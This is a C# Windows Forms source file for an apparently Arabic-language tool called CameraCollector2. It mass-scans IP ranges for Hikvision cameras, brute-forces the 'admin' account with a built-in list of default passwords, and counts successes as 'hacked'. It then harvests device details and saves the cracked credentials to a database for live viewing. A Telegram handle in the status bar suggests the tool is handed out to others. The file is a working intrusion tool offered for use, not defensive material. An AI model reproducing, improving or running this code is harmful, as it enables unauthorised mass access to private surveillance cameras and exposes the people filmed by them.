using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Text.Json;
using System.Threading;
using System.Windows.Forms;

namespace CameraCollector2;

public class MainForm : Form
{
	public static readonly HttpClient httpClient;

	private List<int> Ports;

	private List<string> Passwords;

	private List<Thread> listThreads;

	private ManageIP mip;

	private CancellationTokenSource cts = new CancellationTokenSource();

	private int runningThreads;

	private int hacked;

	private int total;

	private IContainer components;

	private GroupBox groupBox1;

	private ListBox ListBoxPassword;

	private Label lbPassword;

	private TextBox tbPort;

	private Label lbPort;

	private Button btnRemoveIPRange;

	private Button btnAddIPRange;

	private ListBox ListBoxIPRange;

	private Label lbIP;

	private Button btnRemovePassword;

	private Button btnAddPassword;

	private NumericUpDown numThreads;

	private Label lbThread;

	private Button btnExit;

	private Button btnStop;

	private Button btnStart;

	private Button btnOpenDB;

	private StatusStrip statusStrip1;

	private DataGridView dataCamera;

	private DataGridViewTextBoxColumn ID;

	private DataGridViewTextBoxColumn URL;

	private DataGridViewTextBoxColumn IP;

	private DataGridViewTextBoxColumn Port;

	private DataGridViewTextBoxColumn AppPort;

	private DataGridViewTextBoxColumn DDNS;

	private DataGridViewTextBoxColumn Disk;

	private DataGridViewButtonColumn Cam;

	private DataGridViewButtonColumn CamDigital;

	private DataGridViewTextBoxColumn Users;

	private DataGridViewTextBoxColumn Password;

	private ToolStripStatusLabel txtStatus;

	public MainForm()
	{
		InitializeComponent();
		RestoreSettings();
		btnStop.Enabled = false;
	}

	private void dataCamera_CellContentClick(object sender, DataGridViewCellEventArgs e)
	{
		DataGridView senderGrid = (DataGridView)sender;
		if (e.RowIndex >= 0 && senderGrid.Columns[e.ColumnIndex] is DataGridViewButtonColumn)
		{
			new ViewCamera(int.Parse(dataCamera.Rows[e.RowIndex].Cells["ID"].Value.ToString())).Show();
		}
	}

	private void btnAddPassword_Click(object sender, EventArgs e)
	{
		string value = "123456";
		if (InputBox("أدخل كلمة المرور", "أضف كلمة المرور", ref value) == DialogResult.OK)
		{
			ListBoxPassword.Items.Add(value);
		}
	}

	private void btnAddIPRange_Click(object sender, EventArgs e)
	{
		string value = "";
		if (InputBox("إضافة نطاق IP", "إضافة نطاق IP - التنسيق 123.16.0.1/16 أو 123.16.0.1-123.16.255.255", ref value, "123.16.0.1/16 أو 123.16.0.1-123.16.255.255") != DialogResult.OK)
		{
			return;
		}
		bool flag = false;
		value = value.Replace(" ", "");
		if (value.Contains("/"))
		{
			string[] array = value.Split("/");
			if (Utility.checkIpValid(array[0]) && int.TryParse(array[1], out var result) && result > 0 && result < 33)
			{
				ListBoxIPRange.Items.Add(value);
				flag = true;
			}
		}
		if (value.Contains("-"))
		{
			string[] array2 = value.Split("-");
			if (Utility.checkIpValid(array2[0]) && Utility.checkIpValid(array2[1]) && new ManageIP(array2[0], array2[1]).StartIsLowerThanEnd())
			{
				ListBoxIPRange.Items.Add(value);
				flag = true;
			}
		}
		if (!flag)
		{
			MessageBox.Show("نطاق IP الذي أدخلته غير صالح!", "تحذير", MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
		}
	}

	private void MainForm_FormClosing(object sender, FormClosingEventArgs e)
	{
		SaveSettings();
	}

	private void SaveSettings()
	{
		List<string> _IPRanges = new List<string>();
		List<string> _Passwords = new List<string>();
		foreach (string IPRange in ListBoxIPRange.Items)
		{
			_IPRanges.Add(IPRange);
		}
		foreach (string Password in ListBoxPassword.Items)
		{
			_Passwords.Add(Password);
		}
		string settingsJson = JsonSerializer.Serialize(new Settings
		{
			IPRanges = _IPRanges,
			Passwords = _Passwords,
			numThreads = int.Parse(numThreads.Value.ToString()),
			Ports = tbPort.Text
		});
		File.WriteAllText(Directory.GetCurrentDirectory() + "\\settings.json", settingsJson);
	}

	private void RestoreSettings()
	{
		if (!File.Exists(Directory.GetCurrentDirectory() + "\\settings.json"))
		{
			return;
		}
		Settings settings = JsonSerializer.Deserialize<Settings>(File.ReadAllText(Directory.GetCurrentDirectory() + "\\settings.json"));
		numThreads.Value = settings.numThreads;
		tbPort.Text = settings.Ports;
		ListBoxIPRange.Items.Clear();
		foreach (string IPRange in settings.IPRanges)
		{
			ListBoxIPRange.Items.Add(IPRange);
		}
		ListBoxPassword.Items.Clear();
		foreach (string Password in settings.Passwords)
		{
			ListBoxPassword.Items.Add(Password);
		}
	}

	private void btnRemovePassword_Click(object sender, EventArgs e)
	{
		if (ListBoxPassword.SelectedIndex >= 0)
		{
			ListBoxPassword.Items.RemoveAt(ListBoxPassword.SelectedIndex);
		}
	}

	private void btnRemoveIPRange_Click(object sender, EventArgs e)
	{
		if (ListBoxIPRange.SelectedIndex >= 0)
		{
			ListBoxIPRange.Items.RemoveAt(ListBoxIPRange.SelectedIndex);
		}
	}

	private void btnExit_Click(object sender, EventArgs e)
	{
		Close();
	}

	private void DisableForm()
	{
		ListBoxPassword.Enabled = false;
		tbPort.Enabled = false;
		btnRemoveIPRange.Enabled = false;
		btnAddIPRange.Enabled = false;
		ListBoxIPRange.Enabled = false;
		btnRemovePassword.Enabled = false;
		btnAddPassword.Enabled = false;
		numThreads.Enabled = false;
		btnStop.Enabled = true;
		btnStart.Enabled = false;
	}

	private void EnableForm()
	{
		ListBoxPassword.Enabled = true;
		tbPort.Enabled = true;
		btnRemoveIPRange.Enabled = true;
		btnAddIPRange.Enabled = true;
		ListBoxIPRange.Enabled = true;
		btnRemovePassword.Enabled = true;
		btnAddPassword.Enabled = true;
		numThreads.Enabled = true;
		btnStop.Enabled = false;
		btnStart.Enabled = true;
	}

	private void AddToDataGridView(Camera camera, int id)
	{
		int index = dataCamera.Rows.Add();
		dataCamera.Rows[index].Cells["ID"].Value = id.ToString();
		dataCamera.Rows[index].Cells["URL"].Value = "http://" + camera.IP + ":" + camera.Port;
		dataCamera.Rows[index].Cells["IP"].Value = camera.IP;
		dataCamera.Rows[index].Cells["Port"].Value = camera.Port;
		dataCamera.Rows[index].Cells["AppPort"].Value = camera.AppPort;
		dataCamera.Rows[index].Cells["Password"].Value = camera.Password;
		dataCamera.Rows[index].Cells["DDNS"].Value = Utility.GetDomain(camera.DDNS_DomainName, camera.DDNS_HostName);
		dataCamera.Rows[index].Cells["Disk"].Value = camera.DiskSize + " GB";
		dataCamera.Rows[index].Cells["Users"].Value = camera.NumberUsers.ToString();
		dataCamera.Rows[index].Cells["Users"].ToolTipText = camera.DeviceUser;
		dataCamera.Rows[index].Cells["Cam"].Value = camera.AnalogCamera;
		dataCamera.Rows[index].Cells["CamDigital"].Value = camera.DigitalCamera;
	}

	private void btnStart_Click(object sender, EventArgs e)
	{
		cts.Dispose();
		cts = new CancellationTokenSource();
		Ports = Utility.parsePort(tbPort.Text);
		Passwords = GetPass();
		DisableForm();
		List<string> ListIPRange = new List<string>();
		foreach (string IPRange in ListBoxIPRange.Items)
		{
			ListIPRange.Add(IPRange);
		}
		mip = new ManageIP(ListIPRange);
		mainThread();
	}

	private void btnStop_Click(object sender, EventArgs e)
	{
		cts.Cancel();
	}

	private void btnOpenDB_Click(object sender, EventArgs e)
	{
		new ViewData().Show();
	}

	private void mainThread()
	{
		int TotalThread = int.Parse(numThreads.Value.ToString());
		listThreads = new List<Thread>();
		for (int i = 0; i < TotalThread; i++)
		{
			listThreads.Add(new Thread(() =>
			{
				TheardCheck(cts.Token);
			}));
			listThreads[i].Start();
		}
	}

	private async void TheardCheck(CancellationToken token)
	{
		runningThreads++;
		string IP;
		lock (mip)
		{
			IP = mip.getNextIP();
		}
		while (!string.IsNullOrEmpty(IP) && !token.IsCancellationRequested)
		{
			lock (txtStatus)
			{
				txtStatus.Text = $"Status: Checking {IP} - {hacked}/{total}";
			}
			foreach (int Port in Ports)
			{
				if (!Utility.CheckPortOpen(IP, Port) || !Utility.isHikvision(IP, Port, httpClient))
				{
					continue;
				}
				total++;
				foreach (string password in Passwords)
				{
					if (!(await Utility.CheckLogin(IP, Port, "admin", password, httpClient)))
					{
						continue;
					}
					hacked++;
					Hikvision device = new Hikvision(IP, Port, "admin", password);
					device.httpClient = httpClient;
					await device.LoadDeviceInfo();
					int id = InsertOrUpdate(device.camera);
					if (dataCamera.InvokeRequired)
					{
						Invoke((Action)(() =>
						{
							AddToDataGridView(device.camera, id);
						}));
					}
					else
					{
						AddToDataGridView(device.camera, id);
					}
				}
			}
			lock (mip)
			{
				IP = mip.getNextIP();
			}
		}
		runningThreads--;
		if (runningThreads != 0)
		{
			return;
		}
		txtStatus.Text = $"Status: Done - {hacked}/{total}";
		if (btnStart.InvokeRequired)
		{
			Invoke((Action)(() =>
			{
				EnableForm();
			}));
		}
		else
		{
			EnableForm();
		}
	}

	private int InsertOrUpdate(Camera camera)
	{
		camera.CreateAt = DateTime.Now;
		camera.UpdateAt = DateTime.Now;
		int id;
		using (CameraContext db = new CameraContext())
		{
			Camera _camera = db.Cameras.SingleOrDefault((Camera c) => c.DeviceSerialNumber == camera.DeviceSerialNumber);
			if (_camera == null)
			{
				camera.CreateAt = DateTime.Now;
				camera.UpdateAt = DateTime.Now;
				db.Add(camera);
				db.SaveChanges();
				id = camera.CameraId;
			}
			else
			{
				id = _camera.CameraId;
				_camera.IP = camera.IP;
				_camera.Port = camera.Port;
				_camera.AppPort = camera.AppPort;
				_camera.Password = camera.Password;
				_camera.DDNS_DomainName = camera.DDNS_DomainName;
				_camera.DDNS_HostName = camera.DDNS_HostName;
				_camera.NumberUsers = camera.NumberUsers;
				_camera.DeviceUser = camera.DeviceUser;
				_camera.DiskSize = camera.DiskSize;
				_camera.AnalogCamera = camera.AnalogCamera;
				_camera.DigitalCamera = camera.DigitalCamera;
				_camera.UpdateAt = camera.UpdateAt;
				foreach (CameraChannel cameraChannel in camera.CameraChannel)
				{
					for (int i = 0; i < _camera.CameraChannel.Count; i++)
					{
						if (!(cameraChannel.Channel == _camera.CameraChannel[i].Channel))
						{
							_camera.CameraChannel.Add(cameraChannel);
						}
					}
				}
				db.SaveChanges();
			}
		}
		return id;
	}

	private List<string> GetPass()
	{
		List<string> passwords = new List<string>();
		foreach (object? pass in ListBoxPassword.Items)
		{
			passwords.Add(pass.ToString());
		}
		return passwords;
	}

	public static DialogResult InputBox(string title, string promptText, ref string value, string hintText = "")
	{
		Form form = new Form();
		Label label = new Label();
		TextBox textBox = new TextBox();
		Button button = new Button();
		Button button2 = new Button();
		form.Text = title;
		label.Text = promptText;
		textBox.PlaceholderText = hintText;
		textBox.Text = value;
		button.Text = "موافق";
		button2.Text = "الغاء";
		button.DialogResult = DialogResult.OK;
		button2.DialogResult = DialogResult.Cancel;
		label.SetBounds(9, 20, 372, 13);
		textBox.SetBounds(12, 36, 372, 20);
		button.SetBounds(228, 72, 75, 23);
		button2.SetBounds(309, 72, 75, 23);
		label.AutoSize = true;
		textBox.Anchor |= AnchorStyles.Right;
		button.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
		button2.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;
		form.ClientSize = new Size(396, 107);
		form.Controls.AddRange(new Control[4] { label, textBox, button, button2 });
		form.ClientSize = new Size(Math.Max(300, label.Right + 10), form.ClientSize.Height);
		form.FormBorderStyle = FormBorderStyle.FixedDialog;
		form.StartPosition = FormStartPosition.CenterParent;
		form.MinimizeBox = false;
		form.MaximizeBox = false;
		form.AcceptButton = button;
		form.CancelButton = button2;
		DialogResult result = form.ShowDialog();
		value = textBox.Text;
		return result;
	}

	protected override bool ProcessCmdKey(ref Message msg, Keys keyData)
	{
		switch (keyData)
		{
		case Keys.T:
		{
			bool stopped = true;
			for (int j = 0; j < listThreads.Count; j++)
			{
				if (listThreads[j].ThreadState == ThreadState.Running || listThreads[j].ThreadState == ThreadState.Background)
				{
					stopped = false;
					MessageBox.Show($"Thread {j} still running!");
				}
			}
			if (stopped)
			{
				EnableForm();
			}
			return true;
		}
		case Keys.R:
		{
			for (int i = 0; i < listThreads.Count; i++)
			{
				if (listThreads[i].ThreadState != ThreadState.Running && listThreads[i].ThreadState != ThreadState.Background)
				{
					MessageBox.Show($"Thread {i} died!");
				}
			}
			return true;
		}
		default:
			return base.ProcessCmdKey(ref msg, keyData);
		}
	}

	protected override void Dispose(bool disposing)
	{
		if (disposing && components != null)
		{
			components.Dispose();
		}
		base.Dispose(disposing);
	}

	private void InitializeComponent()
	{
		System.Windows.Forms.DataGridViewCellStyle dataGridViewCellStyle = new System.Windows.Forms.DataGridViewCellStyle();
		this.groupBox1 = new System.Windows.Forms.GroupBox();
		this.btnOpenDB = new System.Windows.Forms.Button();
		this.btnExit = new System.Windows.Forms.Button();
		this.btnStop = new System.Windows.Forms.Button();
		this.btnStart = new System.Windows.Forms.Button();
		this.numThreads = new System.Windows.Forms.NumericUpDown();
		this.lbThread = new System.Windows.Forms.Label();
		this.btnRemovePassword = new System.Windows.Forms.Button();
		this.btnAddPassword = new System.Windows.Forms.Button();
		this.ListBoxPassword = new System.Windows.Forms.ListBox();
		this.lbPassword = new System.Windows.Forms.Label();
		this.tbPort = new System.Windows.Forms.TextBox();
		this.lbPort = new System.Windows.Forms.Label();
		this.btnRemoveIPRange = new System.Windows.Forms.Button();
		this.btnAddIPRange = new System.Windows.Forms.Button();
		this.ListBoxIPRange = new System.Windows.Forms.ListBox();
		this.lbIP = new System.Windows.Forms.Label();
		this.statusStrip1 = new System.Windows.Forms.StatusStrip();
		this.dataCamera = new System.Windows.Forms.DataGridView();
		this.txtStatus = new System.Windows.Forms.ToolStripStatusLabel();
		this.ID = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.URL = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.IP = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.Port = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.AppPort = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.DDNS = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.Disk = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.Cam = new System.Windows.Forms.DataGridViewButtonColumn();
		this.CamDigital = new System.Windows.Forms.DataGridViewButtonColumn();
		this.Users = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.Password = new System.Windows.Forms.DataGridViewTextBoxColumn();
		this.groupBox1.SuspendLayout();
		((System.ComponentModel.ISupportInitialize)this.numThreads).BeginInit();
		this.statusStrip1.SuspendLayout();
		((System.ComponentModel.ISupportInitialize)this.dataCamera).BeginInit();
		base.SuspendLayout();
		this.groupBox1.Controls.Add(this.btnOpenDB);
		this.groupBox1.Controls.Add(this.btnExit);
		this.groupBox1.Controls.Add(this.btnStop);
		this.groupBox1.Controls.Add(this.btnStart);
		this.groupBox1.Controls.Add(this.numThreads);
		this.groupBox1.Controls.Add(this.lbThread);
		this.groupBox1.Controls.Add(this.btnRemovePassword);
		this.groupBox1.Controls.Add(this.btnAddPassword);
		this.groupBox1.Controls.Add(this.ListBoxPassword);
		this.groupBox1.Controls.Add(this.lbPassword);
		this.groupBox1.Controls.Add(this.tbPort);
		this.groupBox1.Controls.Add(this.lbPort);
		this.groupBox1.Controls.Add(this.btnRemoveIPRange);
		this.groupBox1.Controls.Add(this.btnAddIPRange);
		this.groupBox1.Controls.Add(this.ListBoxIPRange);
		this.groupBox1.Controls.Add(this.lbIP);
		this.groupBox1.Location = new System.Drawing.Point(12, 12);
		this.groupBox1.Name = "groupBox1";
		this.groupBox1.Size = new System.Drawing.Size(676, 171);
		this.groupBox1.TabIndex = 0;
		this.groupBox1.TabStop = false;
		this.groupBox1.Text = "العدادات";
		this.btnOpenDB.Location = new System.Drawing.Point(575, 108);
		this.btnOpenDB.Name = "btnOpenDB";
		this.btnOpenDB.Size = new System.Drawing.Size(75, 23);
		this.btnOpenDB.TabIndex = 12;
		this.btnOpenDB.Text = "افتح البينات ";
		this.btnOpenDB.UseVisualStyleBackColor = true;
		this.btnOpenDB.Click += new System.EventHandler(this.btnOpenDB_Click);
		this.btnExit.Location = new System.Drawing.Point(575, 137);
		this.btnExit.Name = "btnExit";
		this.btnExit.Size = new System.Drawing.Size(75, 23);
		this.btnExit.TabIndex = 11;
		this.btnExit.Text = "خروج";
		this.btnExit.UseVisualStyleBackColor = true;
		this.btnExit.Click += new System.EventHandler(this.btnExit_Click);
		this.btnStop.Location = new System.Drawing.Point(575, 79);
		this.btnStop.Name = "btnStop";
		this.btnStop.Size = new System.Drawing.Size(75, 23);
		this.btnStop.TabIndex = 10;
		this.btnStop.Text = "توقف";
		this.btnStop.UseVisualStyleBackColor = true;
		this.btnStop.Click += new System.EventHandler(this.btnStop_Click);
		this.btnStart.Location = new System.Drawing.Point(575, 50);
		this.btnStart.Name = "btnStart";
		this.btnStart.Size = new System.Drawing.Size(75, 23);
		this.btnStart.TabIndex = 9;
		this.btnStart.Text = "ابدا";
		this.btnStart.UseVisualStyleBackColor = true;
		this.btnStart.Click += new System.EventHandler(this.btnStart_Click);
		this.numThreads.Location = new System.Drawing.Point(591, 17);
		this.numThreads.Name = "numThreads";
		this.numThreads.Size = new System.Drawing.Size(59, 23);
		this.numThreads.TabIndex = 8;
		this.numThreads.Maximum = 5000m;
		this.numThreads.Minimum = 1m;
		this.numThreads.Value = 100m;
		this.lbThread.AutoSize = true;
		this.lbThread.Location = new System.Drawing.Point(526, 19);
		this.lbThread.Name = "lbThread";
		this.lbThread.Size = new System.Drawing.Size(59, 15);
		this.lbThread.TabIndex = 7;
		this.lbThread.Text = "# الموضوع: ";
		this.btnRemovePassword.Location = new System.Drawing.Point(487, 81);
		this.btnRemovePassword.Name = "btnRemovePassword";
		this.btnRemovePassword.Size = new System.Drawing.Size(25, 25);
		this.btnRemovePassword.TabIndex = 2;
		this.btnRemovePassword.Text = "✖\ufe0f";
		this.btnRemovePassword.UseVisualStyleBackColor = true;
		this.btnRemovePassword.Click += new System.EventHandler(this.btnRemovePassword_Click);
		this.btnAddPassword.Location = new System.Drawing.Point(487, 50);
		this.btnAddPassword.Name = "btnAddPassword";
		this.btnAddPassword.Size = new System.Drawing.Size(25, 25);
		this.btnAddPassword.TabIndex = 2;
		this.btnAddPassword.Text = "✔";
		this.btnAddPassword.UseVisualStyleBackColor = true;
		this.btnAddPassword.Click += new System.EventHandler(this.btnAddPassword_Click);
		this.ListBoxPassword.FormattingEnabled = true;
		this.ListBoxPassword.ItemHeight = 15;
		this.ListBoxPassword.Items.AddRange(new object[6] { "abcd1234", "hd543211", "admin123", "admin12345", "Admin123", "Admin12345" });
		this.ListBoxPassword.Location = new System.Drawing.Point(361, 50);
		this.ListBoxPassword.Name = "ListBoxPassword";
		this.ListBoxPassword.Size = new System.Drawing.Size(120, 109);
		this.ListBoxPassword.TabIndex = 6;
		this.lbPassword.AutoSize = true;
		this.lbPassword.Location = new System.Drawing.Point(295, 50);
		this.lbPassword.Name = "lbPassword";
		this.lbPassword.Size = new System.Drawing.Size(60, 15);
		this.lbPassword.TabIndex = 5;
		this.lbPassword.Text = "الرقم السري:";
		this.tbPort.Location = new System.Drawing.Point(361, 16);
		this.tbPort.Name = "tbPort";
		this.tbPort.Size = new System.Drawing.Size(120, 23);
		this.tbPort.TabIndex = 4;
		this.tbPort.Text = "80-90, 8080, 8888";
		this.lbPort.AutoSize = true;
		this.lbPort.Location = new System.Drawing.Point(295, 19);
		this.lbPort.Name = "lbPort";
		this.lbPort.Size = new System.Drawing.Size(32, 15);
		this.lbPort.TabIndex = 3;
		this.lbPort.Text = "بوت (المنفذ):";
		this.btnRemoveIPRange.Location = new System.Drawing.Point(264, 50);
		this.btnRemoveIPRange.Name = "btnRemoveIPRange";
		this.btnRemoveIPRange.Size = new System.Drawing.Size(25, 25);
		this.btnRemoveIPRange.TabIndex = 2;
		this.btnRemoveIPRange.Text = "✖\ufe0f";
		this.btnRemoveIPRange.UseVisualStyleBackColor = true;
		this.btnRemoveIPRange.Click += new System.EventHandler(this.btnRemoveIPRange_Click);
		this.btnAddIPRange.Location = new System.Drawing.Point(264, 19);
		this.btnAddIPRange.Name = "btnAddIPRange";
		this.btnAddIPRange.Size = new System.Drawing.Size(25, 25);
		this.btnAddIPRange.TabIndex = 2;
		this.btnAddIPRange.Text = "✔";
		this.btnAddIPRange.UseVisualStyleBackColor = true;
		this.btnAddIPRange.Click += new System.EventHandler(this.btnAddIPRange_Click);
		this.ListBoxIPRange.FormattingEnabled = true;
		this.ListBoxIPRange.ItemHeight = 15;
		this.ListBoxIPRange.Items.AddRange(new object[2] { "255.255.255.255-255.255.255.255", "192.168.1.1/24" });
		this.ListBoxIPRange.Location = new System.Drawing.Point(65, 19);
		this.ListBoxIPRange.Name = "ListBoxIPRange";
		this.ListBoxIPRange.Size = new System.Drawing.Size(193, 139);
		this.ListBoxIPRange.TabIndex = 1;
		this.lbIP.AutoSize = true;
		this.lbIP.Location = new System.Drawing.Point(6, 19);
		this.lbIP.Name = "lbIP";
		this.lbIP.Size = new System.Drawing.Size(53, 15);
		this.lbIP.TabIndex = 0;
		this.lbIP.Text = "نطاق IP";
		this.statusStrip1.Items.AddRange(new System.Windows.Forms.ToolStripItem[1] { this.txtStatus });
		this.statusStrip1.Location = new System.Drawing.Point(0, 779);
		this.statusStrip1.Name = "statusStrip1";
		this.statusStrip1.Size = new System.Drawing.Size(1308, 22);
		this.statusStrip1.TabIndex = 1;
		this.statusStrip1.Text = "statusStrip1";
		this.dataCamera.AllowUserToAddRows = false;
		this.dataCamera.AllowUserToDeleteRows = false;
		this.dataCamera.Anchor = System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Bottom | System.Windows.Forms.AnchorStyles.Left | System.Windows.Forms.AnchorStyles.Right;
		this.dataCamera.Columns.AddRange(this.ID, this.URL, this.IP, this.Port, this.AppPort, this.DDNS, this.Disk, this.Cam, this.CamDigital, this.Users, this.Password);
		this.dataCamera.ColumnHeadersHeightSizeMode = System.Windows.Forms.DataGridViewColumnHeadersHeightSizeMode.AutoSize;
		dataGridViewCellStyle.Alignment = System.Windows.Forms.DataGridViewContentAlignment.MiddleLeft;
		dataGridViewCellStyle.BackColor = System.Drawing.SystemColors.Window;
		dataGridViewCellStyle.Font = new System.Drawing.Font("Microsoft Sans Serif", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point);
		dataGridViewCellStyle.ForeColor = System.Drawing.SystemColors.ControlText;
		dataGridViewCellStyle.SelectionBackColor = System.Drawing.SystemColors.Highlight;
		dataGridViewCellStyle.SelectionForeColor = System.Drawing.SystemColors.HighlightText;
		dataGridViewCellStyle.WrapMode = System.Windows.Forms.DataGridViewTriState.False;
		this.dataCamera.DefaultCellStyle = dataGridViewCellStyle;
		this.dataCamera.Location = new System.Drawing.Point(13, 190);
		this.dataCamera.Name = "dataCamera";
		this.dataCamera.Size = new System.Drawing.Size(1283, 574);
		this.dataCamera.TabIndex = 2;
		this.dataCamera.CellContentClick += new System.Windows.Forms.DataGridViewCellEventHandler(this.dataCamera_CellContentClick);
		this.ID.HeaderText = "ID";
		this.ID.Name = "ID";
		this.ID.ReadOnly = true;
		this.ID.Visible = false;
		this.URL.HeaderText = "URL";
		this.URL.Name = "URL";
		this.URL.ReadOnly = true;
		this.URL.Width = 200;
		this.IP.HeaderText = "IP";
		this.IP.Name = "IP";
		this.IP.ReadOnly = true;
		this.Port.HeaderText = "المنفذ";
		this.Port.Name = "Port";
		this.Port.ReadOnly = true;
		this.AppPort.HeaderText = "منفذالتطبيق";
		this.AppPort.Name = "AppPort";
		this.AppPort.ReadOnly = true;
		this.DDNS.HeaderText = "DDNS";
		this.DDNS.Name = "DDNS";
		this.DDNS.ReadOnly = true;
		this.Disk.HeaderText = "سعة التخزين";
		this.Disk.Name = "Disk";
		this.Disk.ReadOnly = true;
		this.Cam.HeaderText = "كاميرا تناظرية";
		this.Cam.Name = "Cam";
		this.Cam.ReadOnly = true;
		this.Cam.Resizable = System.Windows.Forms.DataGridViewTriState.True;
		this.Cam.SortMode = System.Windows.Forms.DataGridViewColumnSortMode.Automatic;
		this.CamDigital.HeaderText = "كاميرا رقمية";
		this.CamDigital.Name = "CamDigital";
		this.CamDigital.ReadOnly = true;
		this.CamDigital.Resizable = System.Windows.Forms.DataGridViewTriState.True;
		this.CamDigital.SortMode = System.Windows.Forms.DataGridViewColumnSortMode.Automatic;
		this.Users.HeaderText = "اليوزر";
		this.Users.Name = "Users";
		this.Users.ReadOnly = true;
		this.Password.HeaderText = "الباسورد";
		this.Password.Name = "Password";
		this.Password.ReadOnly = true;
		this.txtStatus.Name = "txtStatus";
		this.txtStatus.Size = new System.Drawing.Size(45, 17);
		this.txtStatus.Text = "حالة telegram @cam009600: ";
		base.ClientSize = new System.Drawing.Size(1308, 801);
		base.Controls.Add(this.dataCamera);
		base.Controls.Add(this.statusStrip1);
		base.Controls.Add(this.groupBox1);
		this.MinimumSize = new System.Drawing.Size(720, 720);
		base.Name = "MainForm";
		this.groupBox1.ResumeLayout(false);
		this.groupBox1.PerformLayout();
		((System.ComponentModel.ISupportInitialize)this.numThreads).EndInit();
		this.statusStrip1.ResumeLayout(false);
		this.statusStrip1.PerformLayout();
		((System.ComponentModel.ISupportInitialize)this.dataCamera).EndInit();
		base.FormClosing += new System.Windows.Forms.FormClosingEventHandler(this.MainForm_FormClosing);
		base.ResumeLayout(false);
		base.PerformLayout();
	}

	static MainForm()
	{
		httpClient = new HttpClient();
	}
}
